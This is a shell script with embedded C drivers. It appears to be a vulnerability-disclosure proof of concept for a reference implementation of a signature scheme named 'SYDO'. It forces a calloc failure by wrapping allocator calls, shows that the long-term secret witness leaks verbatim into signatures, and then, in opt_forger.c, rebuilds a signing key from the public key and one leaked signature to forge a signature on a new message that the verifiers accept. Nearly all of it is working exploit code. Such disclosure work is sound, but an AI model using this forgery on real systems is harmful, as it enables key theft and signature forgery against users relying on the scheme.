#!/bin/sh
# sign-28-9 (GitHub #347): Reference vole_both silently returns on calloc failure,
# exposing the long-term signing witness verbatim in returned signatures.
#
# In all 6 SYDO Reference_Implementation trees, src/vole_impl.inc:vole_both
# allocates accum = calloc(col_blocks, 16) (160, 256 or 496 B) and returns early
# on NULL from a void function. In src/sydo.c:sydo_ref_sign_from_seed, u is
# allocated with malloc(col_bytes) and XORed with the long-term witness into
# sig[correction_offset..] before returning 0.
#
# This witness checks all 6 Reference trees and Optimized small_vole.inc in source,
# builds Reference sydo_160s, sydo_256s, sydo_512s and Optimized sydo_160s in a
# temporary directory without candidate Makefiles, and proves in fresh exec'd child
# processes:
#   (1) fresh-heap OOM leaks 74/74 (160s), 118/118 (256s) and 224/224 (512s)
#       long-term witness bytes verbatim (100%);
#   (2) post-honest-sign OOM still leaks 68/74 (91.9%), 112/118 (94.9%) and
#       218/224 (97.3%) verbatim because SYDO calls explicit_bzero before free(u);
#   (3) dirty-heap control (freeing an 0xA5-filled chunk of exact size col_bytes
#       immediately before signing) masks the witness bytes;
#   (4) end-to-end fresh-message forgery from pk + leaked OOM sig ONLY is
#       accepted (0) by both unfaulted Reference and Optimized sig_verify;
#   (5) Reference sig_verify rejects cleanly (-1) on vole_both calloc OOM.
set -u
here=$(cd "$(dirname "$0")" && pwd) || exit 2
cd "${NGCC_ROOT:-$here/..}" || exit 2
ID=sign-28-9
CC=${CC:-gcc}
CXX=${CXX:-g++}

for t in "$CC" "$CXX" xargs grep; do
    command -v "$t" >/dev/null 2>&1 || { echo "SKIP $ID: $t not found"; exit 77; }
done
printf 'int main(void){return 0;}\n' | "$CC" -x c -std=c23 -march=native -c -o /dev/null - >/dev/null 2>&1 \
    || { echo "SKIP $ID: $CC does not support -std=c23 -march=native"; exit 77; }
printf 'int main(){return 0;}\n' | "$CXX" -x c++ -std=c++23 -march=native -c -o /dev/null - >/dev/null 2>&1 \
    || { echo "SKIP $ID: $CXX does not support -std=c++23 -march=native"; exit 77; }
printf '#include <immintrin.h>\nint main(void){__m128i a=_mm_setzero_si128();a=_mm_aesenc_si128(a,a);return _mm_cvtsi128_si32(a)&0;}\n' \
    | "$CC" -x c -march=native -o /dev/null - >/dev/null 2>&1 \
    || { echo "SKIP $ID: host compiler/CPU lacks AES-NI/AVX2 for Optimized SYDO control"; exit 77; }

fail() { echo "NOT CONFIRMED $ID: $*"; exit 1; }

REF_ROOT=sign-28/Implementations/Reference_Implementation
OPT_ROOT=sign-28/Implementations/Optimized_Implementation

# 1. Source check across all 6 Reference trees and Optimized control
for setname in sydo_160s sydo_160f sydo_256s sydo_256f sydo_512s sydo_512f; do
    rd="$REF_ROOT/$setname"
    od="$OPT_ROOT/$setname"
    [ -d "$rd" ] || fail "$rd not found"
    [ -d "$od" ] || fail "$od not found"
    grep -qF 'static void vole_both(' "$rd/src/vole_impl.inc" || fail "$rd/src/vole_impl.inc:205 changed"
    grep -qF 'uint8_t* accum = (uint8_t*)calloc(col_blocks, SYDO_REF_VOLE_BLOCK_BYTES);' "$rd/src/vole_impl.inc" || fail "$rd/src/vole_impl.inc:213 changed"
    grep -qF 'u = (uint8_t*)malloc(col_bytes);' "$rd/src/sydo.c" || fail "$rd/src/sydo.c:714 changed"
    grep -qF 'sig[layout.correction_offset + i] ^= witness[i];' "$rd/src/sydo.c" || fail "$rd/src/sydo.c:773 changed"
    grep -qF 'sydo_explicit_bzero(u, col_bytes);' "$rd/src/sydo.c" || fail "$rd/src/sydo.c:852 changed"
    grep -qF 'sydo_ref_vole_sender(params, k, leaves_iter, iv, tweak, NULL, v, u);' "$rd/src/vole_commit_impl.inc" || fail "$rd/src/vole_commit_impl.inc:133 changed"
    grep -qF 'vole_block accum[COL_LEN<P>];' "$od/src/small_vole.inc" || fail "$od/src/small_vole.inc changed"
done
echo "  source: all 6 Reference trees have void vole_both calloc early return and malloc(u) XOR witness; all 6 Optimized trees stack-allocate accum"

tmp=$(mktemp -d) || exit 2
trap 'rm -rf -- "$tmp"' EXIT HUP INT TERM

# 2. Write Reference child-process driver
cat > "$tmp/ref_driver.c" <<'EOF'
#include "SIG_AlgorithmInstance.h"
#include "lib/drng.h"
#include "src/sydo.h"
#include "src/internal.h"
#include "src/vole.h"
#include <stdbool.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>

DRNG_ctx drng_algorithm;

static int in_vole_commit = 0;
static int in_vole_reconstruct = 0;
static int fail_commit_calloc = 0;
static int fail_reconstruct_calloc = 0;
static size_t target_col_blocks = 0;
static int commit_hits = 0;
static int reconstruct_seen = 0;
static int reconstruct_hits = 0;

void *__real_calloc(size_t nmemb, size_t size);
bool __real_sydo_ref_vole_commit(const sydo_ref_paramset_t* params, const uint8_t* seed,
                                 const uint8_t* iv, void* bavc, uint8_t* u, uint8_t* v,
                                 uint8_t* commitment, uint8_t* check);
bool __real_sydo_ref_vole_reconstruct(const sydo_ref_paramset_t* params, const uint8_t* iv,
                                      uint8_t* q, const uint8_t* delta_bytes,
                                      const uint8_t* commitment, const uint8_t* opening,
                                      uint8_t* check);

bool __wrap_sydo_ref_vole_commit(const sydo_ref_paramset_t* params, const uint8_t* seed,
                                 const uint8_t* iv, void* bavc, uint8_t* u, uint8_t* v,
                                 uint8_t* commitment, uint8_t* check) {
    in_vole_commit = 1;
    bool ok = __real_sydo_ref_vole_commit(params, seed, iv, bavc, u, v, commitment, check);
    in_vole_commit = 0;
    return ok;
}

bool __wrap_sydo_ref_vole_reconstruct(const sydo_ref_paramset_t* params, const uint8_t* iv,
                                      uint8_t* q, const uint8_t* delta_bytes,
                                      const uint8_t* commitment, const uint8_t* opening,
                                      uint8_t* check) {
    in_vole_reconstruct = 1;
    reconstruct_seen = 0;
    bool ok = __real_sydo_ref_vole_reconstruct(params, iv, q, delta_bytes, commitment, opening, check);
    in_vole_reconstruct = 0;
    return ok;
}

void *__wrap_calloc(size_t nmemb, size_t size) {
    if (in_vole_commit && fail_commit_calloc && nmemb == target_col_blocks && size == 16) {
        /* Fail only the first vole_both call (i == 0, which writes u) */
        if (commit_hits == 0) {
            commit_hits++;
            return NULL;
        }
    }
    if (in_vole_reconstruct && fail_reconstruct_calloc && nmemb == target_col_blocks && size == 16) {
        /* Skip correction = calloc(...) at vole_commit_impl.inc:166; fail vole_both at call #2 */
        reconstruct_seen++;
        if (reconstruct_seen == 2) {
            reconstruct_hits++;
            return NULL;
        }
    }
    return __real_calloc(nmemb, size);
}

static void seed_drng(unsigned char tag) {
    unsigned char seed[SEEDLEN];
    for (size_t i = 0; i < SEEDLEN; i++) seed[i] = (unsigned char)(tag + i * 11u);
    init_random_number(&drng_algorithm, seed, SEEDLEN);
}

static int write_bin(const char *path, const unsigned char *buf, size_t len) {
    FILE *f = fopen(path, "wb");
    if (!f) return -1;
    size_t nw = fwrite(buf, 1, len, f);
    fclose(f);
    return nw == len ? 0 : -1;
}

static int read_bin(const char *path, unsigned char *buf, size_t len) {
    FILE *f = fopen(path, "rb");
    if (!f) return -1;
    size_t nr = fread(buf, 1, len, f);
    fclose(f);
    return nr == len ? 0 : -1;
}

int main(int argc, char **argv) {
    if (argc < 3) return 2;
    const char *mode = argv[1];
    const char *dir = argv[2];
    const sydo_ref_paramset_t *params = sydo_ref_get_paramset_by_name(ALGORITHM_INSTANCE);
    if (!params) return 2;

    const sydo_ref_signature_layout_t lay = sydo_ref_signature_layout(params);
    const size_t col_blocks = sydo_ref_vole_col_blocks(params);
    const size_t col_bytes = col_blocks * SYDO_REF_VOLE_BLOCK_BYTES;
    const size_t w_off = params->public_key_size + sydo_ref_secpar_bytes(params);
    const size_t w_len = params->witness_size;
    target_col_blocks = col_blocks;

    char p_pk[512], p_sk[512], p_hsig[512], p_osig[512], p_fsig[512];
    snprintf(p_pk, sizeof(p_pk), "%s/%s_pk.bin", dir, params->name);
    snprintf(p_sk, sizeof(p_sk), "%s/%s_sk.bin", dir, params->name);
    snprintf(p_hsig, sizeof(p_hsig), "%s/%s_honest_sig.bin", dir, params->name);
    snprintf(p_osig, sizeof(p_osig), "%s/%s_oom_sig.bin", dir, params->name);
    snprintf(p_fsig, sizeof(p_fsig), "%s/%s_forged_sig.bin", dir, params->name);

    unsigned char msg[] = "sign-28-9 victim message";
    unsigned char fmsg[] = "ATTACK sign-28-9 fresh-message forgery";
    unsigned char wmsg[] = "ATTACK sign-28-9 wrong message";

    if (strcmp(mode, "genkey") == 0) {
        unsigned char *pk = (unsigned char *)calloc(1, params->public_key_size);
        unsigned char *sk = (unsigned char *)calloc(1, params->secret_key_size);
        unsigned char *sn = (unsigned char *)calloc(1, params->signature_size);
        unsigned long long pkl = params->public_key_size, skl = params->secret_key_size, snl = params->signature_size;
        seed_drng(0x21);
        if (sig_keygen(pk, &pkl, sk, &skl) != 0) return 1;
        if (sig_sign(sk, skl, msg, sizeof(msg) - 1, sn, &snl) != 0) return 1;
        if (sig_verify(pk, pkl, sn, snl, msg, sizeof(msg) - 1) != 0) return 1;
        if (write_bin(p_pk, pk, pkl) != 0) return 2;
        if (write_bin(p_sk, sk, skl) != 0) return 2;
        if (write_bin(p_hsig, sn, snl) != 0) return 2;
        free(pk); free(sk); free(sn);
        return 0;
    }

    if (strcmp(mode, "fresh") == 0) {
        /* Fresh exec'd process: load sk into static/stack buffers so heap stays untouched */
        static unsigned char sk_buf[1024];
        static unsigned char sn_buf[70000];
        if (read_bin(p_sk, sk_buf, params->secret_key_size) != 0) return 2;
        unsigned long long snl = params->signature_size;
        seed_drng(0x31);
        fail_commit_calloc = 1;
        commit_hits = 0;
        int rsg = sig_sign(sk_buf, params->secret_key_size, msg, sizeof(msg) - 1, sn_buf, &snl);
        fail_commit_calloc = 0;
        size_t match = 0;
        const unsigned char *wit = sk_buf + w_off;
        for (size_t i = 0; i < w_len; i++) {
            if (sn_buf[lay.correction_offset + i] == wit[i]) match++;
        }
        printf("FRESH %s col_bytes=%zu rsg=%d oom_hits=%d verbatim=%zu/%zu\n",
               params->name, col_bytes, rsg, commit_hits, match, w_len);
        if (write_bin(p_osig, sn_buf, snl) != 0) return 2;
        if (rsg != 0 || commit_hits != 1 || match != w_len) return 1;
        return 0;
    }

    if (strcmp(mode, "fresh_after_kg") == 0) {
        /* Fresh exec'd process with sig_keygen right before OOM sig_sign */
        static unsigned char pk_buf[512], sk_buf[1024], sn_buf[70000];
        unsigned long long pkl = params->public_key_size, skl = params->secret_key_size, snl = params->signature_size;
        seed_drng(0x41);
        if (sig_keygen(pk_buf, &pkl, sk_buf, &skl) != 0) return 1;
        fail_commit_calloc = 1;
        commit_hits = 0;
        int rsg = sig_sign(sk_buf, skl, msg, sizeof(msg) - 1, sn_buf, &snl);
        fail_commit_calloc = 0;
        size_t match = 0;
        const unsigned char *wit = sk_buf + w_off;
        for (size_t i = 0; i < w_len; i++) {
            if (sn_buf[lay.correction_offset + i] == wit[i]) match++;
        }
        printf("FRESH_AFTER_KG %s col_bytes=%zu rsg=%d oom_hits=%d verbatim=%zu/%zu\n",
               params->name, col_bytes, rsg, commit_hits, match, w_len);
        if (rsg != 0 || commit_hits != 1 || match != w_len) return 1;
        return 0;
    }

    if (strcmp(mode, "post_honest") == 0) {
        /* Fresh exec'd process: 1 honest sig_sign, then 1 OOM sig_sign */
        static unsigned char pk_buf[512], sk_buf[1024], sn1[70000], sn2[70000];
        if (read_bin(p_pk, pk_buf, params->public_key_size) != 0) return 2;
        if (read_bin(p_sk, sk_buf, params->secret_key_size) != 0) return 2;
        unsigned long long snl1 = params->signature_size, snl2 = params->signature_size;
        seed_drng(0x51);
        int r1 = sig_sign(sk_buf, params->secret_key_size, msg, sizeof(msg) - 1, sn1, &snl1);
        if (r1 != 0) return 1;
        fail_commit_calloc = 1;
        commit_hits = 0;
        int r2 = sig_sign(sk_buf, params->secret_key_size, msg, sizeof(msg) - 1, sn2, &snl2);
        fail_commit_calloc = 0;
        size_t match = 0;
        const unsigned char *wit = sk_buf + w_off;
        for (size_t i = 0; i < w_len; i++) {
            if (sn2[lay.correction_offset + i] == wit[i]) match++;
        }
        printf("POST_HONEST %s col_bytes=%zu rsg=%d oom_hits=%d verbatim=%zu/%zu (%.1f%%)\n",
               params->name, col_bytes, r2, commit_hits, match, w_len,
               100.0 * (double)match / (double)w_len);
        if (r2 != 0 || commit_hits != 1 || match < w_len - 8) return 1;
        return 0;
    }

    if (strcmp(mode, "dirty_ctrl") == 0) {
        /* Dirty-heap control: free an 0xA5-filled chunk of exact size col_bytes right before OOM sign */
        static unsigned char sk_buf[1024], sn_buf[70000];
        if (read_bin(p_sk, sk_buf, params->secret_key_size) != 0) return 2;
        unsigned char *volatile dirty = (unsigned char *)malloc(col_bytes);
        if (!dirty) return 2;
        memset((void *)dirty, 0xA5, col_bytes);
        free((void *)dirty);

        unsigned long long snl = params->signature_size;
        seed_drng(0x61);
        fail_commit_calloc = 1;
        commit_hits = 0;
        int rsg = sig_sign(sk_buf, params->secret_key_size, msg, sizeof(msg) - 1, sn_buf, &snl);
        fail_commit_calloc = 0;
        size_t match_plain = 0, match_xor_a5 = 0;
        const unsigned char *wit = sk_buf + w_off;
        for (size_t i = 0; i < w_len; i++) {
            if (sn_buf[lay.correction_offset + i] == wit[i]) match_plain++;
            if (sn_buf[lay.correction_offset + i] == (unsigned char)(wit[i] ^ 0xA5)) match_xor_a5++;
        }
        printf("DIRTY_CTRL %s rsg=%d verbatim=%zu/%zu xor_a5=%zu/%zu\n",
               params->name, rsg, match_plain, w_len, match_xor_a5, w_len);
        if (rsg != 0 || match_xor_a5 < w_len - 16) return 1;
        return 0;
    }

    if (strcmp(mode, "verify_forged") == 0) {
        static unsigned char pk_buf[512], sn_buf[70000], hsn_buf[70000];
        if (read_bin(p_pk, pk_buf, params->public_key_size) != 0) return 2;
        if (read_bin(p_fsig, sn_buf, params->signature_size) != 0) return 2;
        if (read_bin(p_hsig, hsn_buf, params->signature_size) != 0) return 2;

        int rv_ok = sig_verify(pk_buf, params->public_key_size, sn_buf, params->signature_size, fmsg, sizeof(fmsg) - 1);
        int rv_bad = sig_verify(pk_buf, params->public_key_size, sn_buf, params->signature_size, wmsg, sizeof(wmsg) - 1);

        fail_reconstruct_calloc = 1;
        reconstruct_hits = 0;
        int rv_oom = sig_verify(pk_buf, params->public_key_size, hsn_buf, params->signature_size, msg, sizeof(msg) - 1);
        fail_reconstruct_calloc = 0;
        printf("REF_VERIFY %s forged_ok=%d forged_wrong_msg=%d verify_oom_reject=%d oom_hits=%d\n",
               params->name, rv_ok, rv_bad, rv_oom, reconstruct_hits);
        if (rv_ok != 0 || rv_bad == 0 || rv_oom != -1 || reconstruct_hits != 1) return 1;
        return 0;
    }

    return 2;
}
EOF

# 3. Write Optimized sydo_160s attacker-forger / cross-verifier driver (takes ONLY pk + oom_sig!)
cat > "$tmp/opt_forger.c" <<'EOF'
#include "SIG_AlgorithmInstance.h"
#include "lib/drng.h"
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>

DRNG_ctx drng_algorithm;

static int read_bin(const char *path, unsigned char *buf, size_t len) {
    FILE *f = fopen(path, "rb");
    if (!f) return -1;
    size_t nr = fread(buf, 1, len, f);
    fclose(f);
    return nr == len ? 0 : -1;
}

static int write_bin(const char *path, const unsigned char *buf, size_t len) {
    FILE *f = fopen(path, "wb");
    if (!f) return -1;
    size_t nw = fwrite(buf, 1, len, f);
    fclose(f);
    return nw == len ? 0 : -1;
}

int main(int argc, char **argv) {
    if (argc < 2) return 2;
    const char *dir = argv[1];
    char p_pk[512], p_osig[512], p_fsig[512];
    snprintf(p_pk, sizeof(p_pk), "%s/sydo_160s_pk.bin", dir);
    snprintf(p_osig, sizeof(p_osig), "%s/sydo_160s_oom_sig.bin", dir);
    snprintf(p_fsig, sizeof(p_fsig), "%s/sydo_160s_forged_sig.bin", dir);

    unsigned long long pk_cap = sig_get_pk_len_bytes();
    unsigned long long sk_cap = sig_get_sk_len_bytes();
    unsigned long long sn_cap = sig_get_sn_len_bytes();

    unsigned char *pk = (unsigned char *)calloc(1, pk_cap);
    unsigned char *oom_sig = (unsigned char *)calloc(1, sn_cap);
    unsigned char *forged_sk = (unsigned char *)calloc(1, sk_cap);
    unsigned char *forged_sig = (unsigned char *)calloc(1, sn_cap);
    if (!pk || !oom_sig || !forged_sk || !forged_sig) return 2;

    if (read_bin(p_pk, pk, pk_cap) != 0) return 2;
    if (read_bin(p_osig, oom_sig, sn_cap) != 0) return 2;

    /* For sydo_160s: vole_commit_size = (1248/8)*(14-1) = 156*13 = 2028; vole_check_size = 22 -> correction_offset = 2050 */
    const size_t correction_offset = 2050;
    const size_t witness_bytes = 74;
    memcpy(forged_sk, pk, pk_cap);
    memset(forged_sk + pk_cap, 0x77, 20); /* arbitrary attacker seed_sk */
    memcpy(forged_sk + pk_cap + 20, oom_sig + correction_offset, witness_bytes);

    unsigned char seed[SEEDLEN];
    for (size_t i = 0; i < SEEDLEN; i++) seed[i] = (unsigned char)(0x88 + i * 3u);
    init_random_number(&drng_algorithm, seed, SEEDLEN);

    unsigned char fmsg[] = "ATTACK sign-28-9 fresh-message forgery";
    unsigned char wmsg[] = "ATTACK sign-28-9 wrong message";
    unsigned long long snl = sn_cap;
    int rsg = sig_sign(forged_sk, sk_cap, fmsg, sizeof(fmsg) - 1, forged_sig, &snl);
    int rv_ok = sig_verify(pk, pk_cap, forged_sig, snl, fmsg, sizeof(fmsg) - 1);
    int rv_bad = sig_verify(pk, pk_cap, forged_sig, snl, wmsg, sizeof(wmsg) - 1);
    printf("OPT_FORGE sydo_160s rsg=%d opt_verify_ok=%d opt_verify_wrong_msg=%d\n", rsg, rv_ok, rv_bad);
    if (rsg != 0 || rv_ok != 0 || rv_bad == 0) return 1;
    if (write_bin(p_fsig, forged_sig, snl) != 0) return 2;

    free(pk); free(oom_sig); free(forged_sk); free(forged_sig);
    return 0;
}
EOF

# 4. Build Reference common objects once, then link ref_160s, ref_256s, ref_512s
mkdir -p "$tmp/ref_obj" "$tmp/opt_obj"
RBASE="$REF_ROOT/sydo_160s"
R_COMMON_FLAGS="-O3 -DNDEBUG -std=c11 -w -I$RBASE/src -I$RBASE/lib -I$RBASE/lib/blake2/ref -DHAVE_SYS_RANDOM_H -DHAVE_GETRANDOM -DSYDO_REF_NGCC"
R_CORE="src/aes.c src/bavc.c src/compat.c src/fields.c src/randomness.c src/sydo.c src/field.c src/hash.c src/macs.c src/primitives.c src/quicksilver.c src/rsd.c src/vole_check.c src/universal_hashing.c src/utils.c src/vole.c lib/auxfunc.c lib/drng.c lib/blake2/ref/blake2b-ref.c"
R_CORE_OBJS=""
: > "$tmp/ref_cmds"
for f in $R_CORE; do
    o="$tmp/ref_obj/$(echo "$f" | tr '/' '_').o"
    echo "$CC $R_COMMON_FLAGS -I$RBASE -c $RBASE/$f -o $o" >> "$tmp/ref_cmds"
    R_CORE_OBJS="$R_CORE_OBJS $o"
done
for p in 160s 256s 512s; do
    RD="$REF_ROOT/sydo_$p"
    echo "$CC $R_COMMON_FLAGS -I$RD -c $RD/SIG_AlgorithmInstance.c -o $tmp/ref_obj/sig_$p.o" >> "$tmp/ref_cmds"
    echo "$CC $R_COMMON_FLAGS -I$RD -c $tmp/ref_driver.c -o $tmp/ref_obj/drv_$p.o" >> "$tmp/ref_cmds"
done
JOBS=${NGCC_JOBS:-$(nproc 2>/dev/null || echo 4)}
xargs -d '\n' -n1 -P"$JOBS" sh -c < "$tmp/ref_cmds" >"$tmp/build_ref.log" 2>&1 || { cat "$tmp/build_ref.log"; fail "Ref build failed"; }
for p in 160s 256s 512s; do
    "$CC" -O3 -DNDEBUG -o "$tmp/ref_$p" "$tmp/ref_obj/drv_$p.o" "$tmp/ref_obj/sig_$p.o" $R_CORE_OBJS \
        -Wl,--wrap=sydo_ref_vole_commit -Wl,--wrap=sydo_ref_vole_reconstruct -Wl,--wrap=calloc >>"$tmp/build_ref.log" 2>&1 \
        || { cat "$tmp/build_ref.log"; fail "Ref link $p failed"; }
done

# Build Optimized sydo_160s for end-to-end forgery & cross-verification
OD="$OPT_ROOT/sydo_160s"
O_INC="-I$OD -I$OD/src -I$OD/lib -I$OD/lib/blake2/sse -DSYDO_API_PARAM_TYPE=sydo_160_s"
O_CFLAGS="-O3 -DNDEBUG -std=c23 -march=native -w"
O_CXXFLAGS="-O3 -DNDEBUG -std=c++23 -march=native -w"
O_OBJS=""
: > "$tmp/opt_cmds"
for f in SIG_AlgorithmInstance.c src/randomness.c lib/auxfunc.c lib/drng.c \
         lib/blake2/sse/blake2b.c lib/blake2/sse/blake2xb.c; do
    o="$tmp/opt_obj/$(echo "$f" | tr '/' '_').o"
    echo "$CC $O_CFLAGS $O_INC -c $OD/$f -o $o" >> "$tmp/opt_cmds"
    O_OBJS="$O_OBJS $o"
done
for f in src/avx2/aes_impl.cpp src/keygen.cpp src/polynomials_constants.cpp src/profile.cpp \
         src/sd_owf_proof.cpp src/sign.cpp src/small_vole.cpp src/sydo.cpp \
         src/sydo_c_api.cpp src/vector_com.cpp src/verify.cpp src/vole_commit.cpp; do
    o="$tmp/opt_obj/$(echo "$f" | tr '/' '_').o"
    echo "$CXX $O_CXXFLAGS $O_INC -c $OD/$f -o $o" >> "$tmp/opt_cmds"
    O_OBJS="$O_OBJS $o"
done
echo "$CC $O_CFLAGS $O_INC -c $tmp/opt_forger.c -o $tmp/opt_obj/forger.o" >> "$tmp/opt_cmds"
xargs -d '\n' -n1 -P"$JOBS" sh -c < "$tmp/opt_cmds" >"$tmp/build_opt.log" 2>&1 || { cat "$tmp/build_opt.log"; fail "Opt build failed"; }
"$CXX" -O3 -DNDEBUG -march=native -o "$tmp/opt_160s" "$tmp/opt_obj/forger.o" $O_OBJS >>"$tmp/build_opt.log" 2>&1 || { cat "$tmp/build_opt.log"; fail "Opt link failed"; }

# 5. Run fresh exec'd child processes for each parameter set and scenario
for p in 160s 256s 512s; do
    "$tmp/ref_$p" genkey "$tmp" || fail "sydo_$p genkey failed"
    out=$("$tmp/ref_$p" fresh "$tmp") || { echo "$out"; fail "sydo_$p fresh-heap leak failed"; }
    echo "  $out"
    out=$("$tmp/ref_$p" fresh_after_kg "$tmp") || { echo "$out"; fail "sydo_$p fresh-after-keygen leak failed"; }
    echo "  $out"
    out=$("$tmp/ref_$p" post_honest "$tmp") || { echo "$out"; fail "sydo_$p post-honest-sign leak failed"; }
    echo "  $out"
done

out=$("$tmp/ref_160s" dirty_ctrl "$tmp") || { echo "$out"; fail "sydo_160s dirty-heap control failed"; }
echo "  $out"
out=$("$tmp/opt_160s" "$tmp") || { echo "$out"; fail "sydo_160s Opt forgery failed"; }
echo "  $out"
out=$("$tmp/ref_160s" verify_forged "$tmp") || { echo "$out"; fail "sydo_160s Ref verify/OOM-reject failed"; }
echo "  $out"

echo "ATTACK $ID SYDO Reference vole_both calloc OOM CONFIRMED: fresh-heap OOM leaks 74/74, 118/118 and 224/224 witness bytes verbatim (and 91.9%-97.3% post-honest-sign), enabling fresh-message forgery accepted by unfaulted Reference and Optimized verifiers"
exit 0
